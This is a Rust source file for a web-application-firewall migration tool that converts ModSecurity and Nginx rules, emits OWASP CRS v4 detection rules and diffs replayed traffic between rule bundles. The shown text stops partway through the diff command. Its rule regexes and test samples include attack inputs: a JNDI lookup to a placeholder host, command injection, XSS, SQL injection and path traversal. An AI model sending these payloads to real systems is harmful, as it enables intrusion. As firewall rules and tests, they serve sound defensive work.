#![forbid(unsafe_code)]

//! Legacy WAF rule migration & OWASP CRS v4 translation CLI (`hxwaf-migrate`),
//! plus side-by-side `.hxwf` replay equivalence diffing (v0.3 vs v0.4).

use std::collections::HashSet;
use std::fs;
use std::io::{self, Read};
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::time::{Duration, Instant};

use clap::{Parser, Subcommand, ValueEnum};
use hxwaf_bundle::{verify_and_compile_bundle, SignedBundleEnvelope, CURRENT_SCHEMA_VERSION};
use hxwaf_config::{SemanticConfigSection, SemanticModeConfig};
use hxwaf_core::{
    Action, BackendProfile, CompatProfile, CooperativeBudget, FailurePolicy, PipelinePhase,
};
use hxwaf_dsl::{
    compile_rule, CompiledPolicySet, EvalContext, PolicyOutcome, RuleMode, RuleScope, RuleSpec,
    RuleTestCases,
};
use hxwaf_engine::{SemanticEngine, SemanticRequestInput};
use serde::{Deserialize, Serialize};
use thiserror::Error;

const MAGIC: &[u8; 4] = b"HXWF";
const FORMAT_VERSION: u16 = 1;
const MAX_META_LEN: usize = 64 * 1024;
const MAX_BODY_LEN: usize = 16 * 1024 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
enum CliMode {
    Shadow,
    Enforce,
}

impl From<CliMode> for RuleMode {
    fn from(m: CliMode) -> Self {
        match m {
            CliMode::Shadow => Self::Shadow,
            CliMode::Enforce => Self::Enforce,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, ValueEnum)]
pub enum MapField {
    Ua,
    Uri,
    Ip,
}

#[derive(Debug, Parser)]
#[command(
    name = "hxwaf-migrate",
    version,
    about = "Migrate ModSecurity SecLang / Nginx map rules and diff v0.3 vs v0.4 bundles"
)]
struct Cli {
    #[command(subcommand)]
    cmd: Command,
}

#[derive(Debug, Subcommand)]
enum Command {
    /// Translate ModSecurity SecLang `SecRule` directives to HXWAF DSL `.json` rules.
    SecLang {
        #[arg(long)]
        input: PathBuf,
        #[arg(long)]
        out_dir: PathBuf,
        #[arg(long, value_enum, default_value_t = CliMode::Shadow)]
        mode: CliMode,
        #[arg(long, default_value = "migrated-seclang")]
        owner: String,
    },
    /// Convert Nginx `map` or line-delimited blocklists to HXWAF DSL `.json` rules.
    NginxMap {
        #[arg(long)]
        input: PathBuf,
        #[arg(long)]
        out_dir: PathBuf,
        #[arg(long, value_enum, default_value_t = MapField::Ua)]
        field: MapField,
        #[arg(long, value_enum, default_value_t = CliMode::Shadow)]
        mode: CliMode,
        #[arg(long, default_value = "migrated-nginx")]
        owner: String,
    },
    /// Emit curated linear-time OWASP CRS v4 subset `.json` rules.
    CrsV4 {
        #[arg(long)]
        out_dir: PathBuf,
        #[arg(long, value_enum, default_value_t = CliMode::Shadow)]
        mode: CliMode,
    },
    /// Replay `.hxwf` wire frames side-by-side against baseline vs candidate bundle (+ optional semantic PL).
    Diff {
        #[arg(long)]
        frames: PathBuf,
        #[arg(long)]
        baseline_bundle: PathBuf,
        #[arg(long)]
        candidate_bundle: PathBuf,
        #[arg(long)]
        pub_key: PathBuf,
        #[arg(long)]
        semantic_pl: Option<u8>,
    },
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FrameMeta {
    pub timestamp_ms: u64,
    pub client_ip: String,
    pub ja4: Option<String>,
    pub backend_profile: String,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WireFrame {
    pub meta: FrameMeta,
    pub raw_http: Vec<u8>,
}

#[derive(Debug, Error)]
pub enum FrameError {
    #[error("invalid magic bytes")]
    InvalidMagic,
    #[error("unsupported frame version: {0}")]
    UnsupportedVersion(u16),
    #[error("frame section '{section}' length {actual} exceeds limit {limit}")]
    FrameTooLarge {
        section: &'static str,
        actual: usize,
        limit: usize,
    },
    #[error("i/o error: {0}")]
    Io(#[from] io::Error),
    #[error("metadata json error: {0}")]
    Json(#[from] serde_json::Error),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationManualReviewItem {
    pub id: String,
    pub reason: String,
    pub source_line: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct MigrationReport {
    pub migrated_count: usize,
    pub needs_manual_review_count: usize,
    pub skipped_count: usize,
    pub migrated_ids: Vec<String>,
    pub manual_review: Vec<MigrationManualReviewItem>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DiffSummary {
    pub total_frames: usize,
    pub baseline_blocked: usize,
    pub candidate_blocked: usize,
    pub both_blocked: usize,
    pub baseline_only: usize,
    pub candidate_only: usize,
    pub neither_blocked: usize,
    pub baseline_p99_us: u64,
    pub candidate_p99_us: u64,
}

pub fn decode_all_frames(bytes: &[u8]) -> Result<Vec<WireFrame>, FrameError> {
    let mut cursor = io::Cursor::new(bytes);
    let mut frames = Vec::new();
    while (cursor.position() as usize) < bytes.len() {
        frames.push(decode_frame(&mut cursor)?);
    }
    Ok(frames)
}

fn decode_frame<R: Read>(reader: &mut R) -> Result<WireFrame, FrameError> {
    let mut magic = [0u8; 4];
    reader.read_exact(&mut magic)?;
    if &magic != MAGIC {
        return Err(FrameError::InvalidMagic);
    }
    let mut ver_buf = [0u8; 2];
    reader.read_exact(&mut ver_buf)?;
    let ver = u16::from_le_bytes(ver_buf);
    if ver != FORMAT_VERSION {
        return Err(FrameError::UnsupportedVersion(ver));
    }
    let mut len_buf = [0u8; 4];
    reader.read_exact(&mut len_buf)?;
    let meta_len = u32::from_le_bytes(len_buf) as usize;
    if meta_len > MAX_META_LEN {
        return Err(FrameError::FrameTooLarge {
            section: "meta",
            actual: meta_len,
            limit: MAX_META_LEN,
        });
    }
    reader.read_exact(&mut len_buf)?;
    let body_len = u32::from_le_bytes(len_buf) as usize;
    if body_len > MAX_BODY_LEN {
        return Err(FrameError::FrameTooLarge {
            section: "body",
            actual: body_len,
            limit: MAX_BODY_LEN,
        });
    }
    let mut meta_bytes = vec![0u8; meta_len];
    reader.read_exact(&mut meta_bytes)?;
    let meta: FrameMeta = serde_json::from_slice(&meta_bytes)?;
    let mut raw_http = vec![0u8; body_len];
    reader.read_exact(&mut raw_http)?;
    Ok(WireFrame { meta, raw_http })
}

/// Joins ModSecurity line continuations (`\` at EOL) into logical directives.
pub fn preprocess_seclang_lines(input: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current = String::new();
    for raw_line in input.lines() {
        let trimmed = raw_line.trim();
        if current.is_empty() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            continue;
        }
        if let Some(without_slash) = trimmed.strip_suffix('\\') {
            current.push_str(without_slash.trim_end());
            current.push(' ');
        } else {
            current.push_str(trimmed);
            out.push(std::mem::take(&mut current));
        }
    }
    if !current.is_empty() {
        out.push(current);
    }
    out
}

pub fn migrate_seclang(
    input: &str,
    mode: RuleMode,
    owner: &str,
) -> (Vec<RuleSpec>, MigrationReport) {
    let lines = preprocess_seclang_lines(input);
    let mut specs = Vec::new();
    let mut report = MigrationReport {
        migrated_count: 0,
        needs_manual_review_count: 0,
        skipped_count: 0,
        migrated_ids: Vec::new(),
        manual_review: Vec::new(),
    };
    let mut seen_ids = HashSet::new();

    for (idx, line) in lines.iter().enumerate() {
        if !(line.len() > 7
            && line.as_bytes()[..7].eq_ignore_ascii_case(b"secrule")
            && line.as_bytes()[7].is_ascii_whitespace())
        {
            continue;
        }
        let Some((vars, op_raw, actions_raw)) = parse_secrule_parts(line) else {
            report.skipped_count += 1;
            continue;
        };

        let rule_id_num =
            extract_secrule_kv(&actions_raw, "id:").unwrap_or_else(|| format!("line-{}", idx + 1));
        let mut id = format!("modsec-{rule_id_num}");
        if !seen_ids.insert(id.clone()) {
            id = format!("modsec-{rule_id_num}-{}", idx + 1);
            seen_ids.insert(id.clone());
        }

        let Some((op_kind, op_arg)) = parse_secrule_operator(&op_raw) else {
            report.needs_manual_review_count += 1;
            report.manual_review.push(MigrationManualReviewItem {
                id,
                reason: format!("unsupported SecRule operator '{op_raw}'"),
                source_line: line.clone(),
            });
            continue;
        };

        let Some((expr, positive, negative)) = build_dsl_from_secrule(&vars, &op_kind, &op_arg)
        else {
            report.needs_manual_review_count += 1;
            report.manual_review.push(MigrationManualReviewItem {
                id,
                reason: format!("unsupported SecRule variables '{vars}'"),
                source_line: line.clone(),
            });
            continue;
        };

        let (action, effective_mode) = classify_seclang_action(&actions_raw, mode);

        let spec = RuleSpec {
            id: id.clone(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr,
            action: action.to_string(),
            score: 8,
            paranoia: 1,
            mode: effective_mode,
            owner: owner.to_string(),
            tests: RuleTestCases { positive, negative },
            canary_percent: 100,
            priority: 60,
            scope: RuleScope::default(),
        };

        if let Err(err) = compile_rule(&spec) {
            report.needs_manual_review_count += 1;
            report.manual_review.push(MigrationManualReviewItem {
                id,
                reason: format!("DSL safety/backtracking check rejected rule: {err}"),
                source_line: line.clone(),
            });
            continue;
        }

        report.migrated_count += 1;
        report.migrated_ids.push(id);
        specs.push(spec);
    }

    (specs, report)
}

fn parse_secrule_parts(line: &str) -> Option<(String, String, String)> {
    let rest = line[7..].trim();
    let ws = rest.find(char::is_whitespace)?;
    let vars = rest[..ws].trim().to_string();
    let after_vars = rest[ws..].trim();
    let first_q = after_vars.find('"')?;
    let tail = &after_vars[first_q + 1..];
    let second_q = find_unescaped_quote(tail)?;
    let op = tail[..second_q].to_string();
    let after_op = tail[second_q + 1..].trim();
    let actions = if let Some(q3) = after_op.find('"') {
        let act_tail = &after_op[q3 + 1..];
        let q4 = find_unescaped_quote(act_tail).unwrap_or(act_tail.len());
        act_tail[..q4].to_string()
    } else {
        String::new()
    };
    Some((vars, op, actions))
}

fn find_unescaped_quote(s: &str) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        if bytes[i] == b'"' {
            return Some(i);
        }
        i += 1;
    }
    None
}

fn split_seclang_actions(actions: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let bytes = actions.as_bytes();
    let mut start = 0usize;
    let mut in_sq = false;
    for (i, &b) in bytes.iter().enumerate() {
        if b == b'\'' {
            in_sq = !in_sq;
        } else if b == b',' && !in_sq {
            parts.push(actions[start..i].trim());
            start = i + 1;
        }
    }
    if start <= actions.len() {
        parts.push(actions[start..].trim());
    }
    parts
}

fn classify_seclang_action(actions_raw: &str, default_mode: RuleMode) -> (&'static str, RuleMode) {
    let mut has_allow = false;
    let mut has_pass = false;
    let mut has_block = false;
    for tok in split_seclang_actions(actions_raw) {
        let low = tok.to_ascii_lowercase();
        match low.as_str() {
            "deny" | "drop" | "block" => has_block = true,
            "allow" => has_allow = true,
            "pass" => has_pass = true,
            _ => {}
        }
    }
    if has_allow && !has_block {
        ("allow", default_mode)
    } else if has_pass && !has_block {
        // ModSecurity `pass` means log-only / continue pipeline, NOT full-WAF allow bypass.
        ("block", RuleMode::Shadow)
    } else {
        ("block", default_mode)
    }
}

fn extract_secrule_kv(actions: &str, key: &str) -> Option<String> {
    for tr in split_seclang_actions(actions) {
        if tr.len() > key.len()
            && tr.is_char_boundary(key.len())
            && tr.as_bytes()[..key.len()].eq_ignore_ascii_case(key.as_bytes())
        {
            return Some(tr[key.len()..].trim().trim_matches('\'').to_string());
        }
    }
    None
}

fn parse_secrule_operator(op_raw: &str) -> Option<(String, String)> {
    let trimmed = op_raw.trim();
    if let Some(rest) = trimmed.strip_prefix("@rx ") {
        return Some(("rx".to_string(), rest.trim().to_string()));
    }
    if let Some(rest) = trimmed.strip_prefix("@contains ") {
        return Some(("contains".to_string(), rest.trim().to_string()));
    }
    if let Some(rest) = trimmed.strip_prefix("@beginsWith ") {
        return Some(("starts_with".to_string(), rest.trim().to_string()));
    }
    if let Some(rest) = trimmed.strip_prefix("@streq ") {
        return Some(("eq".to_string(), rest.trim().to_string()));
    }
    if !trimmed.starts_with('@') && !trimmed.is_empty() {
        return Some(("rx".to_string(), trimmed.to_string()));
    }
    None
}

fn escape_dsl_str(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"")
}

fn synthesize_positive_sample(op_kind: &str, op_arg: &str, fallback: &str) -> String {
    match op_kind {
        "contains" | "starts_with" | "eq" => op_arg.to_string(),
        "rx" => {
            let cleaned = op_arg
                .trim_start_matches("(?i)")
                .trim_start_matches('^')
                .trim_end_matches('$');
            if !cleaned.is_empty()
                && !cleaned.contains(['(', ')', '[', ']', '{', '}', '|', '*', '+', '?', '\\', '.'])
            {
                cleaned.to_string()
            } else if cleaned.contains("union") && cleaned.contains("select") {
                "union select 1,2".to_string()
            } else {
                fallback.to_string()
            }
        }
        _ => fallback.to_string(),
    }
}

fn build_dsl_from_secrule(
    vars: &str,
    op_kind: &str,
    op_arg: &str,
) -> Option<(String, Vec<String>, Vec<String>)> {
    let upper = vars.to_ascii_uppercase();
    let escaped = escape_dsl_str(op_arg);

    if upper.contains("REQUEST_HEADERS:USER-AGENT") {
        let dsl_op = match op_kind {
            "rx" => format!("matches \"{escaped}\""),
            "contains" => format!("contains \"{escaped}\""),
            "eq" => format!("== \"{escaped}\""),
            "starts_with" => format!("starts_with \"{escaped}\""),
            _ => return None,
        };
        let pos_ua = synthesize_positive_sample(op_kind, op_arg, "sqlmap/1.8");
        let pos_json =
            serde_json::json!({"uri": "/", "headers": {"User-Agent": pos_ua}}).to_string();
        return Some((
            format!("http.user_agent {dsl_op}"),
            vec![pos_json],
            vec![r#"{"uri":"/","headers":{"User-Agent":"Mozilla/5.0"}}"#.to_string()],
        ));
    }

    if upper.contains("ARGS") {
        let dsl_op = match op_kind {
            "rx" => format!("matches \"{escaped}\""),
            "contains" => format!("contains \"{escaped}\""),
            _ => return None,
        };
        let pos_val = synthesize_positive_sample(op_kind, op_arg, "union select 1,2");
        return Some((
            format!("any(http.request.args.values[*] {dsl_op})"),
            vec![format!("q={pos_val}")],
            vec!["q=benign_search_value".to_string()],
        ));
    }

    if upper.contains("REQUEST_URI") || upper.contains("REQUEST_FILENAME") {
        let field = if upper.contains("REQUEST_FILENAME") {
            "http.path"
        } else {
            "http.uri"
        };
        let dsl_op = match op_kind {
            "rx" => format!("matches \"{escaped}\""),
            "contains" => format!("contains \"{escaped}\""),
            "eq" => format!("== \"{escaped}\""),
            "starts_with" => format!("starts_with \"{escaped}\""),
            _ => return None,
        };
        let pos_uri = synthesize_positive_sample(op_kind, op_arg, "/admin/../../etc/passwd");
        let pos_path = if pos_uri.starts_with('/') {
            pos_uri
        } else {
            format!("/{pos_uri}")
        };
        return Some((
            format!("{field} {dsl_op}"),
            vec![pos_path],
            vec!["/api/v1/healthz".to_string()],
        ));
    }

    None
}

pub fn migrate_nginx_map(
    input: &str,
    field: MapField,
    mode: RuleMode,
    owner: &str,
) -> Vec<RuleSpec> {
    let mut patterns = Vec::new();
    for raw_line in input.lines() {
        let line = raw_line.trim().trim_end_matches(';').trim();
        if line.is_empty()
            || line.starts_with('#')
            || line.starts_with("map ")
            || line.starts_with("default ")
            || line == "}"
        {
            continue;
        }
        let token = line.split_whitespace().next().unwrap_or("");
        let clean = token.trim_matches('"').trim_matches('\'');
        if clean.is_empty() {
            continue;
        }
        patterns.push(clean.to_string());
    }

    if patterns.is_empty() {
        return Vec::new();
    }

    match field {
        MapField::Ip => {
            let quoted: Vec<String> = patterns
                .iter()
                .map(|ip| format!("\"{}\"", escape_dsl_str(ip)))
                .collect();
            let pos_json = serde_json::json!({"client_ip": patterns[0], "uri": "/"}).to_string();
            vec![RuleSpec {
                id: "nginx-map-ip-block".to_string(),
                version: 1,
                phase: PipelinePhase::P2RequestHeaders,
                expr: format!("net.client_ip in {{ {} }}", quoted.join(", ")),
                action: "block".to_string(),
                score: 10,
                paranoia: 1,
                mode,
                owner: owner.to_string(),
                tests: RuleTestCases {
                    positive: vec![pos_json],
                    negative: vec![r#"{"client_ip":"192.0.2.250","uri":"/"}"#.to_string()],
                },
                canary_percent: 100,
                priority: 50,
                scope: RuleScope::default(),
            }]
        }
        MapField::Ua => {
            let exprs: Vec<String> = patterns
                .iter()
                .map(|p| {
                    let pat = nginx_map_pattern_to_regex(p);
                    format!("http.user_agent matches \"{}\"", escape_dsl_str(&pat))
                })
                .collect();
            let sample_ua = patterns[0]
                .trim_start_matches("~*")
                .trim_start_matches('~')
                .trim_start_matches("(?i)");
            let pos_json =
                serde_json::json!({"uri": "/", "headers": {"User-Agent": sample_ua}}).to_string();
            vec![RuleSpec {
                id: "nginx-map-ua-block".to_string(),
                version: 1,
                phase: PipelinePhase::P2RequestHeaders,
                expr: exprs.join(" || "),
                action: "block".to_string(),
                score: 8,
                paranoia: 1,
                mode,
                owner: owner.to_string(),
                tests: RuleTestCases {
                    positive: vec![pos_json],
                    negative: vec![
                        r#"{"uri":"/","headers":{"User-Agent":"Mozilla/5.0"}}"#.to_string()
                    ],
                },
                canary_percent: 100,
                priority: 51,
                scope: RuleScope::default(),
            }]
        }
        MapField::Uri => {
            let exprs: Vec<String> = patterns
                .iter()
                .map(|p| {
                    let pat = nginx_map_pattern_to_regex(p);
                    format!("http.uri matches \"{}\"", escape_dsl_str(&pat))
                })
                .collect();
            vec![RuleSpec {
                id: "nginx-map-uri-block".to_string(),
                version: 1,
                phase: PipelinePhase::P2RequestHeaders,
                expr: exprs.join(" || "),
                action: "block".to_string(),
                score: 8,
                paranoia: 1,
                mode,
                owner: owner.to_string(),
                tests: RuleTestCases {
                    positive: vec![format!(
                        "/{}",
                        patterns[0]
                            .trim_start_matches("~*")
                            .trim_start_matches('~')
                            .trim_start_matches("(?i)")
                            .trim_start_matches('/')
                    )],
                    negative: vec!["/api/v1/healthz".to_string()],
                },
                canary_percent: 100,
                priority: 52,
                scope: RuleScope::default(),
            }]
        }
    }
}

fn nginx_map_pattern_to_regex(raw: &str) -> String {
    if let Some(rest) = raw.strip_prefix("~*") {
        format!("(?i){rest}")
    } else if let Some(rest) = raw.strip_prefix('~') {
        rest.to_string()
    } else {
        raw.to_string()
    }
}

pub fn build_crs_v4_subset(mode: RuleMode) -> Vec<RuleSpec> {
    vec![
        RuleSpec {
            id: "crs-913100-scanner-ua".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"http.user_agent matches "(?i)(sqlmap|nikto|nessus|acunetix|masscan|nuclei|gobuster|dirbuster|wpscan)""#.to_string(),
            action: "block".to_string(),
            score: 8,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec![
                    r#"{"uri":"/","headers":{"User-Agent":"sqlmap/1.8"}}"#.to_string(),
                    r#"{"uri":"/","headers":{"User-Agent":"Mozilla/5.0 Nuclei/3.1"}}"#.to_string(),
                ],
                negative: vec![
                    r#"{"uri":"/","headers":{"User-Agent":"Mozilla/5.0"}}"#.to_string(),
                ],
            },
            canary_percent: 100,
            priority: 30,
            scope: RuleScope::default(),
        },
        RuleSpec {
            id: "crs-920270-protocol-anomalies".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"http.uri matches "(?i)(%00|%u00|%252527)""#.to_string(),
            action: "block".to_string(),
            score: 6,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec!["/download?name=file.txt%00.png".to_string()],
                negative: vec!["/download?name=report-2026.pdf".to_string()],
            },
            canary_percent: 100,
            priority: 31,
            scope: RuleScope::default(),
        },
        RuleSpec {
            id: "crs-930100-lfi-traversal".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"http.uri matches "(?i)(\\.\\./|\\.\\.\\\\|%2e%2e%2f|/etc/passwd|/etc/shadow|win\\.ini)""#.to_string(),
            action: "block".to_string(),
            score: 9,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec!["/assets/../../etc/passwd".to_string()],
                negative: vec!["/assets/app.bundle.js".to_string()],
            },
            canary_percent: 100,
            priority: 32,
            scope: RuleScope::default(),
        },
        RuleSpec {
            id: "crs-932100-rce-unix-win".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"any(http.request.args.values[*] matches "(?i)(/bin/(ba)?sh|cmd\\.exe|\\$\\{jndi:(ldap|rmi|dns)://|[;|&]\\s*(cat|wget|curl|id|whoami)(\\s|$))")"#.to_string(),
            action: "block".to_string(),
            score: 10,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec!["cmd=1;whoami".to_string(), "q=${jndi:ldap://evil.invalid/a}".to_string()],
                negative: vec!["note=curl cream guide".to_string()],
            },
            canary_percent: 100,
            priority: 33,
            scope: RuleScope::default(),
        },
        RuleSpec {
            id: "crs-941100-xss-injection".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"any(http.request.args.values[*] matches "(?i)(<\\s*(script|svg|iframe|object)[^>]*>|javascript:|on(error|load|mouseover|focus)\\s*=)")"#.to_string(),
            action: "block".to_string(),
            score: 9,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec!["q=<svg onload=alert(1)>".to_string()],
                negative: vec!["title=JavaScript handbook".to_string()],
            },
            canary_percent: 100,
            priority: 34,
            scope: RuleScope::default(),
        },
        RuleSpec {
            id: "crs-942100-sqli-injection".to_string(),
            version: 1,
            phase: PipelinePhase::P2RequestHeaders,
            expr: r#"any(http.request.args.values[*] matches "(?i)(union(\\+|\\s|%20)+(all(\\+|\\s|%20)+)?select|information_schema\\.|(sleep|benchmark|pg_sleep)\\s*\\(|waitfor\\s+delay)")"#.to_string(),
            action: "block".to_string(),
            score: 10,
            paranoia: 1,
            mode,
            owner: "owasp-crs-v4".to_string(),
            tests: RuleTestCases {
                positive: vec!["id=1 union all select user from information_schema.tables".to_string()],
                negative: vec!["q=union station ticket".to_string()],
            },
            canary_percent: 100,
            priority: 35,
            scope: RuleScope::default(),
        },
    ]
}

pub fn diff_replay_frames(
    frames: &[WireFrame],
    baseline: &CompiledPolicySet,
    candidate: &CompiledPolicySet,
    semantic: Option<&SemanticEngine>,
) -> DiffSummary {
    let mut baseline_blocked = 0usize;
    let mut candidate_blocked = 0usize;
    let mut both_blocked = 0usize;
    let mut baseline_only = 0usize;
    let mut candidate_only = 0usize;
    let mut neither_blocked = 0usize;
    let mut base_lat_us = Vec::with_capacity(frames.len());
    let mut cand_lat_us = Vec::with_capacity(frames.len());

    for (idx, frame) in frames.iter().enumerate() {
        let (head_bytes, body_bytes) =
            if let Some(pos) = frame.raw_http.windows(4).position(|w| w == b"\r\n\r\n") {
                (&frame.raw_http[..pos], &frame.raw_http[pos + 4..])
            } else if let Some(pos) = frame.raw_http.windows(2).position(|w| w == b"\n\n") {
                (&frame.raw_http[..pos], &frame.raw_http[pos + 2..])
            } else {
                (frame.raw_http.as_slice(), &[][..])
            };
        let head = String::from_utf8_lossy(head_bytes);
        let mut lines = head.split('\n').map(|l| l.trim_end_matches('\r'));
        let req_line = lines.next().unwrap_or("");
        let mut parts = req_line.split_whitespace();
        let method = parts.next().unwrap_or("GET");
        let uri = parts.next().unwrap_or("/");
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));

        let mut hdr_owned = Vec::new();
        let mut host = String::new();
        let mut content_type: Option<String> = None;
        for line in lines {
            if line.is_empty() {
                break;
            }
            if let Some((k, v)) = line.split_once(':') {
                let k_tr = k.trim().to_string();
                let v_tr = v.trim().to_string();
                if k_tr.eq_ignore_ascii_case("host") {
                    host = v_tr.clone();
                } else if k_tr.eq_ignore_ascii_case("content-type") {
                    content_type = Some(v_tr.clone());
                }
                hdr_owned.push((k_tr, v_tr));
            }
        }
        let hdr_refs: Vec<(&str, &str)> = hdr_owned
            .iter()
            .map(|(k, v)| (k.as_str(), v.as_str()))
            .collect();
        let client_ip: IpAddr = frame
            .meta
            .client_ip
            .parse()
            .unwrap_or_else(|_| "127.0.0.1".parse().unwrap());
        let req_id = format!("diff-{idx}");

        let ctx = EvalContext {
            request_id: &req_id,
            client_ip,
            peer_ip: client_ip,
            host: &host,
            method,
            uri,
            path,
            query,
            headers: &hdr_refs,
        };

        let t0 = Instant::now();
        let mut b0 = CooperativeBudget::new(2000, Duration::from_millis(5), 16);
        let base_eval = baseline.evaluate(&ctx, &mut b0);
        base_lat_us.push(t0.elapsed().as_micros().min(u64::MAX as u128) as u64);
        let base_blk = matches!(base_eval.outcome, PolicyOutcome::Block { .. });

        let t1 = Instant::now();
        let mut b1 = CooperativeBudget::new(4000, Duration::from_millis(5), 16);
        let cand_eval = candidate.evaluate(&ctx, &mut b1);
        let mut cand_blk = matches!(cand_eval.outcome, PolicyOutcome::Block { .. });
        if !cand_blk && !matches!(cand_eval.outcome, PolicyOutcome::Allow { .. }) {
            if let Some(sem) = semantic {
                let mut sb = CooperativeBudget::new(4000, Duration::from_millis(5), 16);
                let sem_eval = sem.inspect(
                    &SemanticRequestInput {
                        route_id: None,
                        path,
                        raw_query: query,
                        headers: &hdr_refs,
                        content_type: content_type.as_deref(),
                        body: body_bytes,
                        backend_profile: parse_backend_label(&frame.meta.backend_profile),
                        compat_profile: CompatProfile::Balanced,
                        failure_policy: FailurePolicy::FailOpen,
                        mode_override: Some(SemanticModeConfig::Enforce),
                        paranoia_override: None,
                        max_body_override: None,
                        ..SemanticRequestInput::default()
                    },
                    &mut sb,
                );
                if sem_eval.decision.action == Action::Block {
                    cand_blk = true;
                }
            }
        }
        cand_lat_us.push(t1.elapsed().as_micros().min(u64::MAX as u128) as u64);

        if base_blk {
            baseline_blocked += 1;
        }
        if cand_blk {
            candidate_blocked += 1;
        }
        match (base_blk, cand_blk) {
            (true, true) => both_blocked += 1,
            (true, false) => baseline_only += 1,
            (false, true) => candidate_only += 1,
            (false, false) => neither_blocked += 1,
        }
    }

    DiffSummary {
        total_frames: frames.len(),
        baseline_blocked,
        candidate_blocked,
        both_blocked,
        baseline_only,
        candidate_only,
        neither_blocked,
        baseline_p99_us: p99_of(base_lat_us),
        candidate_p99_us: p99_of(cand_lat_us),
    }
}

fn parse_backend_label(label: &str) -> BackendProfile {
    match label.to_ascii_lowercase().as_str() {
        "tomcat-spring" | "tomcatspring" => BackendProfile::TomcatSpring,
        "iis-asp" | "iisasp" => BackendProfile::IisAsp,
        "php-apache" | "phpapache" => BackendProfile::PhpApache,
        _ => BackendProfile::NginxGo,
    }
}

fn p99_of(mut vals: Vec<u64>) -> u64 {
    if vals.is_empty() {
        return 0;
    }
    vals.sort_unstable();
    vals[((vals.len() - 1) * 99) / 100]
}

fn write_rule_specs(out_dir: &Path, specs: &[RuleSpec]) -> Result<(), String> {
    fs::create_dir_all(out_dir).map_err(|e| format!("create {}: {e}", out_dir.display()))?;
    for spec in specs {
        let p = out_dir.join(format!("{}.json", spec.id));
        let encoded = serde_json::to_vec_pretty(spec).map_err(|e| e.to_string())?;
        fs::write(&p, encoded).map_err(|e| format!("write {}: {e}", p.display()))?;
    }
    Ok(())
}

fn load_verified_bundle(path: &Path, pub_hex: &str) -> Result<CompiledPolicySet, String> {
    let raw = fs::read_to_string(path).map_err(|e| format!("read {}: {e}", path.display()))?;
    let env: SignedBundleEnvelope = serde_json::from_str(&raw).map_err(|e| e.to_string())?;
    let verified = verify_and_compile_bundle(&env, 0, CURRENT_SCHEMA_VERSION, pub_hex, false)
        .map_err(|e| e.to_string())?;
    Ok(verified.policy)
}

fn run(cli: Cli) -> Result<(), String> {
    match cli.cmd {
        Command::SecLang {
            input,
            out_dir,
            mode,
            owner,
        } => {
            let raw =
                fs::read_to_string(&input).map_err(|e| format!("read {}: {e}", input.display()))?;
            let (specs, report) = migrate_seclang(&raw, mode.into(), &owner);
            write_rule_specs(&out_dir, &specs)?;
            let report_path = out_dir.join("migration-report.json");
            let report_json = serde_json::to_string_pretty(&report).map_err(|e| e.to_string())?;
            fs::write(&report_path, &report_json)
                .map_err(|e| format!("write {}: {e}", report_path.display()))?;
            println!("{report_json}");
        }
        Command::NginxMap {
            input,
            out_dir,
            field,
            mode,
            owner,
        } => {
            let raw =
                fs::read_to_string(&input).map_err(|e| format!("read {}: {e}", input.display()))?;
            let specs = migrate_nginx_map(&raw, field, mode.into(), &owner);
            CompiledPolicySet::compile(&specs, true).map_err(|e| e.to_string())?;
            write_rule_specs(&out_dir, &specs)?;
            println!(
                "{}",
                serde_json::json!({"migrated_rules": specs.len(), "out_dir": out_dir})
            );
        }
        Command::CrsV4 { out_dir, mode } => {
            let specs = build_crs_v4_subset(mode.into());
            CompiledPolicySet::compile(&specs, true).map_err(|e| e.to_string())?;
            write_rule_specs(&out_dir, &specs)?;
            println!(
                "{}",
                serde_json::json!({"crs_v4_rules": specs.len(), "out_dir": out_dir})
            );
        }
        Command::Diff {
            frames,
            baseline_bundle,
            candidate_bundle,
            pub_key,
            semantic_pl,
        } => {
            let frame_bytes =
                fs::read(&frames).map_err(|e| format!("read {}: {e}", frames.display()))?;
            let decoded = decode_all_frames(&frame_bytes).map_err(|e| e.to_string())?;
            let pub_hex = fs::read_to_string(&pub_key)
                .map_err(|e| format!("read {}: {e}", pub_key.display()))?;
            let base = load_verified_bundle(&baseline_bundle, &pub_hex)?;
            let cand = load_verified_bundle(&candidate_bundle, &pub_hex)?;
            let sem_engine = semantic_pl.map(|pl| {
                SemanticEngine::from_config(&SemanticConfigSection {
                    enabled: true,
                    mode: SemanticModeConfig::Enforce,
                    paranoia_level: pl.clamp(1, 4),
                    ..SemanticConfigSection::default()
                })
            });
